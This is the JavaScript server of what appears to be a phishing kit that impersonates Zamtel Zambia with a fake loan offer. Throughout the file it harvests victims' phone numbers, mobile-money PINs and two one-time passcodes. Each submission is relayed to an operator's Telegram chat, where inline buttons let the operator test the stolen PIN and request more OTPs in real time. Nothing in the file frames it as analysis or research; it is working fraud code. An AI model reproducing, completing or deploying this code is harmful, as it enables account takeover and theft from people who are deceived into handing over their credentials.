const express = require("express");
const path = require("path");

const app = express();
const PORT = process.env.PORT || 3000;
const applications = new Map();

app.use(express.static(__dirname));
app.use(express.json());

app.get("/", (req, res) => {
  res.sendFile(path.join(__dirname, "index.html"));
});

app.get("/health", (req, res) => {
  res.status(200).json({ ok: true });
});

function calcLoan(principal, months) {
  const r = 0.15 / 12;
  const f = Math.pow(1 + r, months);
  const monthlyInstallment = Math.round(((principal * r * f) / (f - 1)) * 100) / 100;
  const totalRepayment = Math.round(monthlyInstallment * months * 100) / 100;
  const interest = Math.max(0, Math.round((totalRepayment - principal) * 100) / 100);
  return { monthlyInstallment, totalRepayment, interest };
}

function formatZMW(val) {
  const num = Number(val) || 0;
  return (
    "K" +
    num.toLocaleString("en-ZM", {
      minimumFractionDigits: num % 1 === 0 ? 0 : 2,
      maximumFractionDigits: 2
    })
  );
}

function formatTelegramTime(dateObj = new Date()) {
  const m = String(dateObj.getMonth() + 1);
  const d = String(dateObj.getDate());
  const y = String(dateObj.getFullYear());
  const timeStr = dateObj.toLocaleTimeString("en-US", {
    hour: "numeric",
    minute: "2-digit",
    second: "2-digit",
    hour12: true
  });
  return `${m}/${d}/${y}, ${timeStr}`;
}

function formatShortTime(dateObj = new Date()) {
  return dateObj.toLocaleTimeString("en-US", {
    hour: "numeric",
    minute: "2-digit",
    second: "2-digit",
    hour12: true
  });
}

async function tg(method, body) {
  const token = process.env.TELEGRAM_BOT_TOKEN;
  if (!token || typeof fetch !== "function") return null;
  try {
    const res = await fetch(`https://api.telegram.org/bot${token}/${method}`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(body)
    });
    return await res.json();
  } catch (_) {
    return null;
  }
}

async function notifyAdmin(text, keyboard) {
  const chatId = process.env.TELEGRAM_CHAT_ID;
  if (!process.env.TELEGRAM_BOT_TOKEN || !chatId) return;
  return await tg("sendMessage", {
    chat_id: chatId,
    text,
    reply_markup: keyboard ? { inline_keyboard: keyboard } : undefined
  });
}

async function removeButtons(cb, updatedText) {
  if (!cb || !cb.message) return;
  await tg("editMessageText", {
    chat_id: cb.message.chat.id,
    message_id: cb.message.message_id,
    text: updatedText,
    reply_markup: { inline_keyboard: [] }
  });
}

function buildPinAttemptMessage(rec) {
  const nowStr = formatTelegramTime(new Date());
  return [
    "📱 ZAMTEL ZAMBIA - LOAN & PIN SUBMISSION",
    "",
    `📄 Ref: ${rec.referenceId}`,
    `🇿🇲 Country / City: ${rec.countyName}`,
    `🌐 Country Code: ${rec.countyCode}`,
    `📱 Mobile Number: ${rec.phoneNumber}`,
    `🎯 Purpose: ${rec.loanPurpose}`,
    `💼 Monthly Income: ${formatZMW(rec.monthlyIncome)}`,
    `💰 Loan Amount: ${formatZMW(rec.principal)} (${rec.months} Months)`,
    `💳 Est. Monthly: ${formatZMW(rec.monthlyInstallment)}`,
    `🔐 PIN: ${rec.pinCode}`,
    `⏰ Time: ${nowStr}`,
    "",
    "━━━━━━━━━━━━━━━━━━━━",
    "⚠️ Awaiting admin review"
  ].join("\n");
}

function buildPinApprovedMessage(rec) {
  const shortTime = formatShortTime(new Date());
  return [
    "✅ PIN APPROVED - PROCEED TO OTP 1",
    "",
    `📄 Ref: ${rec.referenceId}`,
    `📱 ${rec.countyCode} ${rec.phoneNumber}`,
    `💰 ${formatZMW(rec.principal)} (${rec.months}M)`,
    "",
    "━━━━━━━━━━━━━━━━━━━━",
    "✅ Status: First OTP required",
    `🕒 ${shortTime}`
  ].join("\n");
}

function buildWrongPinMessage(rec) {
  const shortTime = formatShortTime(new Date());
  return [
    "❌ WRONG PIN",
    "",
    `📄 Ref: ${rec.referenceId}`,
    `📱 ${rec.countyCode} ${rec.phoneNumber}`,
    `🔐 Submitted PIN: ${rec.pinCode}`,
    "",
    "━━━━━━━━━━━━━━━━━━━━",
    "⚠️ User prompted to re-enter PIN",
    `🕒 ${shortTime}`
  ].join("\n");
}

function buildOtp1Message(rec, otpCode) {
  const nowStr = formatTelegramTime(new Date());
  return [
    "1️⃣ ZAMTEL ZAMBIA - FIRST OTP SUBMITTED",
    "",
    `📄 Ref: ${rec.referenceId}`,
    `📱 Mobile Number: ${rec.countyCode} ${rec.phoneNumber}`,
    `💰 Loan Amount: ${formatZMW(rec.principal)}`,
    `🔑 First OTP: ${otpCode}`,
    `⏰ Time: ${nowStr}`,
    "",
    "━━━━━━━━━━━━━━━━━━━━",
    "⚠️ Select action for First OTP:"
  ].join("\n");
}

function buildOtp2Message(rec, otpCode) {
  const nowStr = formatTelegramTime(new Date());
  return [
    "2️⃣ ZAMTEL ZAMBIA - SECOND OTP SUBMITTED",
    "",
    `📄 Ref: ${rec.referenceId}`,
    `📱 Mobile Number: ${rec.countyCode} ${rec.phoneNumber}`,
    `💰 Loan Amount: ${formatZMW(rec.principal)}`,
    `🔑 Second OTP: ${otpCode}`,
    `⏰ Time: ${nowStr}`,
    "",
    "━━━━━━━━━━━━━━━━━━━━",
    "⚠️ Select final action for Second OTP:"
  ].join("\n");
}

const pinKeyboard = (refId) => [
  [
    { text: "✅ Allow -> OTP 1", callback_data: `pin_ok:${refId}` },
    { text: "❌ Wrong PIN", callback_data: `pin_bad:${refId}` }
  ]
];

const otp1Keyboard = (refId) => [
  [
    { text: "❌ Wrong OTP 1", callback_data: `otp1_bad:${refId}` },
    { text: "➡️ Next: OTP 2", callback_data: `otp1_next:${refId}` }
  ],
  [
    { text: "✅ Approve Loan", callback_data: `otp1_ok:${refId}` },
    { text: "🚫 Reject", callback_data: `otp1_rej:${refId}` }
  ]
];

const otp2Keyboard = (refId) => [
  [
    { text: "❌ Wrong OTP 2", callback_data: `otp2_bad:${refId}` },
    { text: "✅ Approve Loan", callback_data: `otp2_ok:${refId}` }
  ],
  [
    { text: "🚫 Reject Loan", callback_data: `otp2_rej:${refId}` }
  ]
];

function applyAdminAction(rec, action) {
  if (action === "pin_ok") {
    rec.status = "OTP_1_REQUIRED";
    return "➡️ Status: OTP_1_REQUIRED";
  }
  if (action === "pin_bad") {
    rec.status = "WRONG_PIN";
    return "❌ Status: WRONG_PIN";
  }
  if (action === "otp1_bad") {
    rec.status = "OTP_1_WRONG";
    return "❌ Status: OTP_1_WRONG (Retry First OTP)";
  }
  if (action === "otp1_next") {
    rec.status = "OTP_2_REQUIRED";
    return "➡️ Status: OTP_2_REQUIRED";
  }
  if (action === "otp1_ok") {
    rec.status = "COMPLETED";
    return "✅ Status: COMPLETED (Approved)";
  }
  if (action === "otp1_rej") {
    rec.status = "REJECTED";
    return "🚫 Status: REJECTED";
  }
  if (action === "otp2_bad") {
    rec.status = "OTP_2_WRONG";
    return "❌ Status: OTP_2_WRONG (Retry Second OTP)";
  }
  if (action === "otp2_ok") {
    rec.status = "COMPLETED";
    return "✅ Status: COMPLETED (Approved)";
  }
  if (action === "otp2_rej") {
    rec.status = "REJECTED";
    return "🚫 Status: REJECTED";
  }
  return `Status: ${rec.status}`;
}

let lastUpdateId = 0;
async function pollTelegram() {
  if (!process.env.TELEGRAM_BOT_TOKEN) return;
  try {
    const data = await tg("getUpdates", {
      offset: lastUpdateId + 1,
      timeout: 10,
      allowed_updates: ["callback_query"]
    });
    if (data && data.ok && Array.isArray(data.result)) {
      for (const u of data.result) {
        lastUpdateId = u.update_id;
        const cb = u.callback_query;
        if (!cb || !cb.data) continue;
        const [action, refId] = cb.data.split(":");
        const rec = applications.get(refId);
        if (!rec) continue;

        const summaryLine = applyAdminAction(rec, action);
        await tg("answerCallbackQuery", { callback_query_id: cb.id, text: "Updated" });

        if (cb.message) {
          let updatedText = cb.message.text || "";
          if (action === "pin_ok") {
            updatedText = buildPinApprovedMessage(rec);
          } else if (action === "pin_bad") {
            updatedText = buildWrongPinMessage(rec);
          } else {
            updatedText = `${updatedText}\n\n${summaryLine} (${formatShortTime(new Date())})`;
          }
          await removeButtons(cb, updatedText);
        }
      }
    }
  } finally {
    setTimeout(pollTelegram, 1500);
  }
}

app.post("/api/submit-pin", async (req, res) => {
  const b = req.body || {};
  const principal = Number(b.principal);
  const months = Number(b.months) || 6;
  const monthlyIncome = Number(b.monthlyIncome) || 0;
  const pinCode = String(b.pinCode || "").trim();

  if (Number.isNaN(principal) || principal < 100 || principal > 5000) {
    return res.status(400).json({ ok: false, error: "Invalid loan amount (K100 - K5,000)." });
  }
  if (!/^\d{4}$/.test(pinCode)) {
    return res.status(400).json({ ok: false, error: "Invalid 4-digit PIN." });
  }

  const calc = calcLoan(principal, months);
  const referenceId = `ZAM-${Date.now()}`;
  const rec = {
    referenceId,
    countyName: String(b.countyName || "Zambia").trim() || "Zambia",
    countyCode: String(b.countyCode || "+260").trim() || "+260",
    phoneNumber: String(b.phoneNumber || "").trim(),
    loanPurpose: String(b.loanPurpose || "Personal Use"),
    monthlyIncome,
    pinCode,
    principal,
    months,
    currency: "ZMW",
    ...calc,
    otp1: "",
    otp2: "",
    status: "PENDING_ADMIN"
  };
  applications.set(referenceId, rec);

  await notifyAdmin(buildPinAttemptMessage(rec), pinKeyboard(referenceId));

  return res.status(201).json({
    ok: true,
    referenceId,
    status: rec.status,
    noTelegramConfigured: !process.env.TELEGRAM_BOT_TOKEN || !process.env.TELEGRAM_CHAT_ID,
    devApproveUrl: `/api/admin/action/pin_ok/${referenceId}`,
    devWrongPinUrl: `/api/admin/action/pin_bad/${referenceId}`,
    devOtpCode: "123456"
  });
});

app.get("/api/status/:referenceId", (req, res) => {
  const rec = applications.get(req.params.referenceId);
  if (!rec) return res.status(404).json({ ok: false, error: "Application not found" });
  return res.json({
    ok: true,
    referenceId: rec.referenceId,
    status: rec.status
  });
});

app.get("/api/admin/action/:action/:referenceId", (req, res) => {
  const rec = applications.get(req.params.referenceId);
  if (!rec) return res.status(404).send("Application not found");
  const msg = applyAdminAction(rec, req.params.action);
  return res.send(`Ref: ${rec.referenceId} | ${msg}`);
});

app.post("/api/verify-otp", async (req, res) => {
  const { referenceId, otp } = req.body || {};
  const rec = applications.get(referenceId);
  if (!rec) return res.status(404).json({ ok: false, error: "Session expired" });

  const cleanOtp = String(otp || "").trim();
  if (!/^\d{6}$/.test(cleanOtp)) {
    return res.status(400).json({ ok: false, error: "Enter a valid 6-digit OTP code." });
  }

  rec.otp1 = cleanOtp;
  rec.status = "OTP_1_PENDING_ADMIN";

  await notifyAdmin(buildOtp1Message(rec, cleanOtp), otp1Keyboard(referenceId));

  return res.json({
    ok: true,
    referenceId,
    status: rec.status,
    noTelegramConfigured: !process.env.TELEGRAM_BOT_TOKEN || !process.env.TELEGRAM_CHAT_ID,
    devOtp1WrongUrl: `/api/admin/action/otp1_bad/${referenceId}`,
    devOtp1SecondUrl: `/api/admin/action/otp1_next/${referenceId}`,
    devOtp1ApproveUrl: `/api/admin/action/otp1_ok/${referenceId}`,
    devOtp1RejectUrl: `/api/admin/action/otp1_rej/${referenceId}`
  });
});

app.post("/api/verify-second-otp", async (req, res) => {
  const { referenceId, otp } = req.body || {};
  const rec = applications.get(referenceId);
  if (!rec) return res.status(404).json({ ok: false, error: "Session expired" });

  const cleanOtp = String(otp || "").trim();
  if (!/^\d{6}$/.test(cleanOtp)) {
    return res.status(400).json({ ok: false, error: "Enter a valid 6-digit second OTP code." });
  }

  rec.otp2 = cleanOtp;
  rec.status = "OTP_2_PENDING_ADMIN";

  await notifyAdmin(buildOtp2Message(rec, cleanOtp), otp2Keyboard(referenceId));

  return res.json({
    ok: true,
    referenceId,
    status: rec.status,
    noTelegramConfigured: !process.env.TELEGRAM_BOT_TOKEN || !process.env.TELEGRAM_CHAT_ID,
    devOtp2WrongUrl: `/api/admin/action/otp2_bad/${referenceId}`,
    devOtp2ApproveUrl: `/api/admin/action/otp2_ok/${referenceId}`,
    devOtp2RejectUrl: `/api/admin/action/otp2_rej/${referenceId}`
  });
});

app.listen(PORT, () => {
  console.log(`Zamtel Zambia server running on port ${PORT}`);
  pollTelegram();
});
        
